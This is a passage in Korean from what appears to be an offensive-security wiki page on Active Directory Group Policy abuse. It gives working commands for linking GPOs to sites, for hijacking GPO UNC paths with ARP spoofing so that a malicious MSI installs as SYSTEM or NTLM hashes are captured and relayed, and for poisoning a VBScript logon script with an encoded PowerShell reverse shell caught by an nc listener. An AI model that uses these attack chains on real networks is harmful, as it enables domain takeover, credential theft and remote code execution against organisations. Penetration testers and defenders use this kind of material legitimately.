다음을 사용하여 대상 DC의 사이트를 확인합니다`Get-ADDomainController -Filter * -Server root.example | Select-Object HostName,Site`.<sup>[[23]](#references)</sup> **컴퓨터 측** 작업이 포함된 자식 도메인 GPO를 준비합니다, 예를 들어 [앞서](#abuse-gpo---new-gpoimmediatetask) 설명한 즉시 작업이 있습니다. GroupPolicyBackdoor는 컴퓨터 이름 필터를 사용해 작업을 삽입할 수 있습니다. 그러면 사이트 내에서 작업을 실행할 호스트를 제한할 수 있습니다.<sup>[[20]](#references)[[22]](#references)</sup> 대상 컴퓨터에 자식 도메인 GPO에 대한 **읽기** 및 **그룹 정책 적용** 권한이 있고, LDAP와 SMB를 통해 해당 GPC/GPT에 접근할 수 있는지 확인합니다.<sup>[[20]](#references)[[24]](#references)</sup>

**자식 DC에서** SYSTEM으로 실행 중인 셸에서 `New-GPLink`가 `-Server`를 사용해 바로 그 DC를 가리키도록 합니다. 이 재정의를 하지 않으면 cmdlet이 다른 DC에 연결할 수 있으며, 이 경우 자식 DC의 로컬 SYSTEM SID에는 사이트 쓰기 권한이 없습니다. cmdlet이 자식 도메인에서 GPO를 확인하도록 `-Domain`을 지정합니다.<sup>[[19]](#references)[[21]](#references)</sup>

```powershell
$siteDN = 'CN=Default-First-Site-Name,CN=Sites,CN=Configuration,DC=root,DC=example'
New-GPLink -Name 'Controlled-Child-GPO' -Target $siteDN -Domain child.root.example -Server child-dc.child.root.example
Get-ADObject -Identity $siteDN -Server child-dc.child.root.example -Properties gPLink | Select-Object -ExpandProperty gPLink
```

구성 파티션 복제와 정책 새로 고침이 완료될 때까지 기다린 다음, `gPLink` 값만 확인하지 말고 **대상 DC에 적용된 결과 정책**을 검증합니다. 대상에서 자식 도메인 GPO에 액세스할 수 없거나 필터링되면 이 경로는 실패합니다. 신뢰 경계의 맥락은 [포리스트 권한 상승](../#exploit-writeable-configuration-nc)을 참조하세요.<sup>[[19]](#references)[[20]](#references)</sup>

### <span class="translation-source-anchor" id="writegplink--unc-path-hijacking-arp-spoofing"></span>WriteGPLink + UNC 경로 하이재킹(ARP 스푸핑)

OU/도메인에 대한 `WriteGPLink` 권한이 있으면 대상 컨테이너의 `gPLink` 특성을 수정하여 GPO 자체를 편집하지 않고도 **기존 GPO를 강제로 적용**할 수 있습니다. 연결된 GPO가 이미 **UNC 경로** (`\\HOST\share\...`)를 통해 원격 콘텐츠를 참조하는 경우 유용합니다. 인증된 사용자는 **SYSVOL**을 읽을 수 있으므로 오프라인에서 재사용 가능한 정책을 찾을 수 있습니다.<sup>[[11]](#references)</sup>

상위 수준의 작업 흐름:

1. BloodHound를 사용해 OU에 대한 `WriteGPLink` 권한이 있는 보안 주체를 찾고, 해당 OU 내의 컴퓨터/사용자를 열거합니다.
2. `SYSVOL`을 읽기 전용으로 복제하고 GPO를 분석하여 UNC 경로를 참조하는 **소프트웨어 설치**, **드라이브 매핑** (`Drives.xml`), **로그온/시작 스크립트**를 찾습니다.
3. DFS/도메인 네임스페이스 경로보다 **직접 호스트 이름** (예: `\\DC02\share\pkg.msi`)을 가리키는 정책을 우선하세요. 호스트 이름 기반 경로는 L2 스푸핑으로 리디렉션하기 더 쉽기 때문입니다.
4. 선택한 GPO GUID를 대상 OU의 `gPLink`에 추가하여 피해자가 이미 존재하는 해당 정책을 처리하게 합니다.
5. 같은 브로드캐스트 도메인에서 UNC 호스트에 ARP 스푸핑을 수행하고 해당 IP를 로컬에 연결하면(`ip addr add <target_ip>/32 dev <iface>`), 피해자의 SMB 트래픽이 사용자 호스트로 전달됩니다.
6. 공격자 SMB 서버(예: `smbserver.py`)에서 예상되는 경로/파일 이름을 제공하고 정상적인 정책 처리를 기다립니다.

`SYSVOL` 수집 및 GPO 상관관계 분석 예:

```bash
mkdir -p /mnt/$DOMAIN/SYSVOL/
mount -t cifs -o username=$USER,password=$PASS,domain=$DOMAIN,ro "//$DC_IP/SYSVOL" "/mnt/$DOMAIN/SYSVOL/"
rsync -av --exclude="PolicyDefinitions" --update /mnt/$DOMAIN/SYSVOL .
python3 parse_sysvol.py software -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py drives -s <SYSVOL> -b <BloodHound_Folder>
python3 parse_sysvol.py scripts -s <SYSVOL> -b <BloodHound_Folder>
```

기존 GPO를 대상 OU에 연결:

```bash
python3 link_gpo.py -u <user> -p '<pass>' -d <domain> -dc-ip <dc_ip> \
  --gpo-guid '{<gpo-guid>}' --target-ou "OU=<TargetOU>,DC=<domain>,DC=<tld>"
```

#### <span class="translation-source-anchor" id="software-installation-unc-hijack---system"></span>소프트웨어 설치 UNC 하이재킹 -> SYSTEM

연결된 GPO가 UNC 경로의 MSI를 배포하는 경우, 클라이언트는 **컴퓨터 시작** 중에 MSI를 가져와 **`NT AUTHORITY\SYSTEM`** 권한으로 설치합니다. 참조된 호스트를 스푸핑하고 **동일한 공유/경로/이름**으로 악성 MSI를 제공하면, `WriteGPLink`를 **SYSVOL을 수정하지 않고도** SYSTEM 권한의 코드 실행으로 이어지게 할 수 있습니다.

중요한 제약 사항:

- **시점이 중요합니다**: 새 링크는 정책 새로 고침 시(일반적으로 약 90분마다) 적용되지만, **Software Installation**은 대개 **재부팅** 시 실행됩니다.
- Windows Installer는 일반적으로 패키지 **`ProductCode`** 를 사용해 배포 상태를 추적합니다. 제품이 이미 설치되어 있으면 배포가 건너뛰어질 수 있습니다.
- 설치 프로그램이 거부하지 않도록, 악성 MSI를 수정해 해당 MSI의 **`ProductCode`** 와 **`PackageCode`** 가 GPO에서 예상하는 정상 패키지의 값과 일치하게 만드세요.
- 이전 `.aas` 광고 파일이 `SYSVOL`에 남아 있을 수 있으므로, 이를 이용하기 전에 배포가 여전히 활성 상태로 보이는지 확인하세요.

```bash
ip addr add <unc_host_ip>/32 dev <iface>
arpspoof-ng -i <iface> -t <victim1>,<victim2> -s <unc_host_ip>
smbserver.py <share> ./payloads -smb2support --interface-address <unc_host_ip> -debug -ts
```

#### <span class="translation-source-anchor" id="drive-map-unc-hijack---ntlm-capture--webdav-relay"></span>드라이브 매핑 UNC 하이재킹 -> NTLM 캡처 / WebDAV 릴레이

`Drives.xml`의 GPP 드라이브 매핑은 로그온 또는 재연결 중에 사용자가 구성된 UNC 경로에 인증하도록 합니다. 참조된 호스트를 스푸핑하면 **NetNTLMv2**를 캡처할 수 있습니다. SMB 연결을 의도적으로 실패시키면 Windows가 **WebDAV**로 재시도하면서 **HTTP를 통한 NTLM**을 전송할 수 있습니다. 이는 **LDAP(S)**, **AD CS** 또는 **SMB**로 릴레이하기에 훨씬 유연합니다.

#### <span class="translation-source-anchor" id="logonstartup-script-unc-hijack"></span>로그온/시작 스크립트 UNC 하이재킹

`SYSVOL`에서 발견되는 UNC 호스팅 스크립트에도 같은 방식이 적용됩니다:

- **로그온 스크립트**는 대개 **사용자** 컨텍스트에서 실행됩니다.
- **시작 스크립트**는 대개 **컴퓨터 / SYSTEM** 컨텍스트에서 실행됩니다.

스크립트 경로가 스푸핑 가능한 호스트 이름을 가리키면 UNC 호스트를 리디렉션하고 예상 위치에서 대체 스크립트 콘텐츠를 제공하세요.

## <span class="translation-source-anchor" id="sysvolnetlogon-logon-script-poisoning"></span>SYSVOL/NETLOGON 로그온 스크립트 변조

`\\<dc>\SYSVOL\<domain>\scripts\` 또는 `\\<dc>\NETLOGON\` 아래의 쓰기 가능한 경로를 이용하면 GPO를 통해 사용자 로그온 시 실행되는 로그온 스크립트를 변조할 수 있습니다. 이 경우 로그온하는 사용자의 보안 컨텍스트에서 코드를 실행할 수 있습니다.

### <span class="translation-source-anchor" id="locate-logon-scripts"></span>로그온 스크립트 찾기
- 사용자 특성에서 구성된 로그온 스크립트를 확인하세요:

```powershell
Get-DomainUser -Identity <user> -Properties scriptPath, scriptpath
```

- 도메인 공유를 검색해 스크립트를 가리키는 바로 가기나 참조를 찾으세요:

```bash
# NetExec spider (authenticated)
netexec smb <dc_fqdn> -u <user> -p <pass> -M spider_plus
```

- `.lnk` 파일을 분석해 대상이 SYSVOL/NETLOGON을 가리키는지 확인하세요(유용한 DFIR 기법이며, GPO에 직접 접근할 수 없는 공격자에게도 도움이 됩니다):

```bash
# LnkParse3
lnkparse login.vbs.lnk
# Example target revealed:
# C:\Windows\SYSVOL\sysvol\<domain>\scripts\login.vbs
```

- BloodHound는 해당 속성이 있으면 사용자 개체의 로그온 스크립트 특성인 `scriptPath`를 표시합니다. GPO에서 구성한 로그온 스크립트는 별도의 정책 참조이므로 해당 GPO도 검사하세요.

### <span class="translation-source-anchor" id="validate-write-access-dont-trust-share-listings"></span>쓰기 권한 확인(공유 목록을 그대로 믿지 마세요)
자동화 도구에서는 해당 스크립트에 별도의 NTFS ACL이 적용되어 있어도 SYSVOL/NETLOGON이 읽기 전용으로 표시될 수 있습니다. 해당 파일과 상위 디렉터리를 먼저 읽기 전용으로 검사하세요. 일치하는 Allow ACE도 후보로 남겨 두어야 합니다. 실제 SMB 및 NTFS 액세스 권한, Deny ACE, 현재 토큰이 모두 중요하기 때문입니다:

```powershell
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts\login.vbs' |
  Format-List Owner,AccessToString
Get-Acl -LiteralPath '\\dc.example.test\SYSVOL\example.test\scripts' |
  Format-List Owner,AccessToString
```

승인된 쓰기 테스트는 대상에 맞게 수행하고 되돌릴 수 있어야 하며, 원본 스크립트를 백업한 후 복원해야 합니다. 액세스 권한을 테스트하려고 정상적으로 작동하는 로그온 스크립트를 덮어쓰지 마세요. 쓰기에 성공하면 다음 사용자의 로그온 시 실행될 수 있습니다.

### <span class="translation-source-anchor" id="poison-a-vbscript-logon-script-for-rce"></span>RCE를 위해 VBScript 로그온 스크립트에 악성 코드를 삽입하기
PowerShell 리버스 셸을 실행하는 명령을 추가하고(revshells.com에서 생성), 업무 기능이 중단되지 않도록 기존 로직을 유지하세요:

```vb
' At top of login.vbs
Set cmdshell = CreateObject("Wscript.Shell")
cmdshell.run "powershell -e <BASE64_PAYLOAD>"

' Existing mappings remain
MapNetworkShare "\\\\<dc_fqdn>\\apps", "V"
MapNetworkShare "\\\\<dc_fqdn>\\docs", "L"
```

호스트에서 수신 대기하며 다음 대화형 로그온을 기다리세요:

```bash
rlwrap -cAr nc -lnvp 443
```

Notes:
- 실행은 로그온한 사용자의 토큰으로 이루어집니다(SYSTEM이 아님). 범위는 해당 스크립트를 적용하는 GPO 링크(OU, 사이트, 도메인)입니다.
- 사용 후 원래 콘텐츠와 타임스탬프를 복원하여 정리하세요.


## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Active Directory ACL/ACE 악용](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/abusing-active-directory-acls-aces)
- [2] [권한 계정 및 토큰 권한](https://www.ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [3] [BloodHound 1.3 – ACL 공격 경로 업데이트](https://wald0.com/?p=112)
- [4] [ActiveDirectoryRights 열거형 - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryrights?view=netframework-4.7.2)
- [5] [Active Directory에서 ACL을 사용한 권한 상승](https://blog.fox-it.com/2018/04/26/escalating-privileges-with-acls-in-active-directory/)
- [6] [Active Directory 권한 및 권한 계정 검색](https://adsecurity.org/?p=3658)
- [7] [ActiveDirectoryAccessRule 생성자 - Microsoft Learn](https://learn.microsoft.com/en-us/dotnet/api/system.directoryservices.activedirectoryaccessrule.-ctor?view=netframework-4.7.2#System_DirectoryServices_ActiveDirectoryAccessRule__ctor_System_Security_Principal_IdentityReference_System_DirectoryServices_ActiveDirectoryRights_System_Security_AccessControl_AccessControlType_)
- [8] [BloodyAD – Linux에서 AD 특성/UAC 작업 수행](https://github.com/CravateRouge/bloodyAD)
- [9] [Samba – net rpc(그룹 멤버십)](https://www.samba.org/)
- [10] [HTB Puppy: AD ACL 악용, KeePassXC Argon2 크래킹, DPAPI 복호화로 DC 관리자 권한 획득](https://0xdf.gitlab.io/2025/09/27/htb-puppy.html)
- [11] [TrustedSec - ARP Around and Find Out: GPO UNC 경로를 하이재킹하여 코드 실행 및 NTLM 릴레이 수행](https://trustedsec.com/blog/arp-around-and-find-out-hijacking-gpo-unc-paths-for-code-execution-and-ntlm-relay)
- [12] [GPOddity: NTLM 릴레이 등을 통한 Active Directory GPO 악용](https://www.synacktiv.com/publications/gpoddity-exploiting-active-directory-gpos-through-ntlm-relaying-and-more)
- [13] [OU가 장난을 치나요? - Petros Koutroumpis](https://labs.withsecure.com/publications/ou-having-a-laugh)
- [14] [OUned.py: Active Directory의 숨겨진 조직 구성 단위 ACL 공격 벡터 악용](https://www.synacktiv.com/publications/ounedpy-exploiting-hidden-organizational-units-acl-attack-vectors-in-active-directory)
- [15] [네트워크에서 합법적인 Active Directory 서비스 시뮬레이션: GPO 악용 사례](https://synacktiv.com/en/publications/simulating-legitimate-active-directory-services-on-the-network-the-case-of-gpo.html)
- [16] [Synacktiv GPOddity](https://github.com/synacktiv/GPOddity)
- [17] [Synacktiv OUned](https://github.com/synacktiv/OUned)
- [18] [HTB: Hercules — OU 이동 및 상속된 ACL 악용](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [19] [도메인 간 보안 경계로서의 SID 필터링? (4부) - 사이트 GPO 공격](https://itm8.com/articles/sid-filter-as-security-boundary-between-domains-part-4)
- [20] [숨겨진 사이트: Active Directory 사이트 열거 및 공격](https://www.synacktiv.com/en/publications/site-unseen-enumerating-and-attacking-active-directory-sites)
- [21] [New-GPLink - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/grouppolicy/new-gplink?view=windowsserver2025-ps)
- [22] [GroupPolicyBackdoor](https://github.com/synacktiv/GroupPolicyBackdoor)
- [23] [Get-ADDomainController - Microsoft Learn](https://learn.microsoft.com/en-us/powershell/module/activedirectory/get-addomaincontroller?view=windowsserver2025-ps)
- [24] [Windows의 그룹 정책 범위 - Microsoft Learn](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/group-policy/group-policy-scope)
{{#include ../../../banners/hacktricks-training.md}}
